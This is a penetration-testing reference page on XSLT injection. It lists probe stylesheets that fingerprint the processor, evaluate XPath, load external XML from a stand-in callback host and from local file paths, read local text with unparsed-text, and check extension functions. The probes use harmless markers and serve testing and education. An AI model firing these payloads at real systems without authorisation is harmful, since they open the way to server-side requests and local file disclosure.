---
title: XSLT Injection
description: >-
  XSLT stylesheet probes for processor identification, expression evaluation, XML document loading, and extension capabilities.
icon: file-export
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XSLT Injection

## XSLT Injection — Stylesheets & Processor Capabilities

{% hint style="info" %}
**What is XSLT Injection?**

XSLT injection occurs when input changes an XSLT stylesheet or an XPath expression evaluated during a transformation. An attacker-controlled stylesheet can use the processor's available functions and resource loaders. XSLT version, extension registration, and file or network access settings determine which capabilities exist.
{% endhint %}

<details open>

<summary>Minimal Transformation</summary>

The stylesheet below produces a fixed marker for any well-formed XML input. An XML parsing failure and a transformation failure are different signals.

{% code title="Marker-only XSLT 1.0 stylesheet" overflow="wrap" %}
```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:template match="/">XSLT_MARKER</xsl:template>
</xsl:stylesheet>
```
{% endcode %}

{% code title="Simple input document for a local fixture" overflow="wrap" %}
```xml
<probe><label>XSLT_MARKER</label></probe>
```
{% endcode %}

</details>

<details open>

<summary>Processor Fingerprinting</summary>

The following xsl:value-of elements belong inside a template in a complete stylesheet; they are not standalone XML transformations.

{% code title="Report the declared XSLT processor version" overflow="wrap" %}
```xml
<xsl:value-of select="system-property('xsl:version')"/>
```
{% endcode %}

{% code title="Report the processor vendor" overflow="wrap" %}
```xml
<xsl:value-of select="system-property('xsl:vendor')"/>
```
{% endcode %}

{% code title="Report the processor vendor URL" overflow="wrap" %}
```xml
<xsl:value-of select="system-property('xsl:vendor-url')"/>
```
{% endcode %}

{% code title="Evaluate an XPath arithmetic expression" overflow="wrap" %}
```xml
<xsl:value-of select="6 * 8"/>
```
{% endcode %}

{% code title="Read a known field from the input XML" overflow="wrap" %}
```xml
<xsl:value-of select="/probe/label"/>
```
{% endcode %}

</details>

<details open>

<summary>External XML Documents</summary>

The XSLT 1.0 document() function loads XML. It is not a general text-file reader; plain text files often fail XML parsing.

{% code title="Load a controlled XML callback document" overflow="wrap" %}
```xml
<xsl:value-of select="document('https://callback.example/xslt/probe-01.xml')/probe/label"/>
```
{% endcode %}

Serve `<probe><label>XSLT_MARKER</label></probe>` from the callback path. The processor must permit network access.

{% code title="Load a local XML fixture" overflow="wrap" %}
```xml
<xsl:value-of select="document('file:///tmp/xslt-marker.xml')/probe/label"/>
```
{% endcode %}

Requires an existing well-formed XML file and file access permitted by the processor.

{% code title="Count nodes in an external XML document" overflow="wrap" %}
```xml
<xsl:value-of select="count(document('https://callback.example/xslt/probe-02.xml')/probe/label)"/>
```
{% endcode %}

A zero count may reflect a namespace mismatch rather than blocked fetching.

</details>

<details open>

<summary>Version & Extension Checks</summary>

Functions can exist yet be denied access to specific resources. Availability is not the same as execution permission.

{% code title="Check document() availability" overflow="wrap" %}
```xml
<xsl:value-of select="function-available('document')"/>
```
{% endcode %}

{% code title="Check an XSLT 2.0 text-reader capability" overflow="wrap" %}
```xml
<xsl:value-of select="function-available('unparsed-text')"/>
```
{% endcode %}

{% code title="Read a local text marker on XSLT 2.0+" overflow="wrap" %}
```xml
<xsl:value-of select="unparsed-text('file:///tmp/xslt-marker.txt')"/>
```
{% endcode %}

Requires a processor supporting the function, a suitable stylesheet version, and allowed file access.

{% code title="Probe an extension namespace without invoking it" overflow="wrap" %}
```xml
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:ex="urn:example:extension">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:value-of select="function-available('ex:probe')"/>
  </xsl:template>
</xsl:stylesheet>
```
{% endcode %}

Replace the namespace and function with a documented extension for the identified processor; there is no universal XSLT command-execution function.

</details>

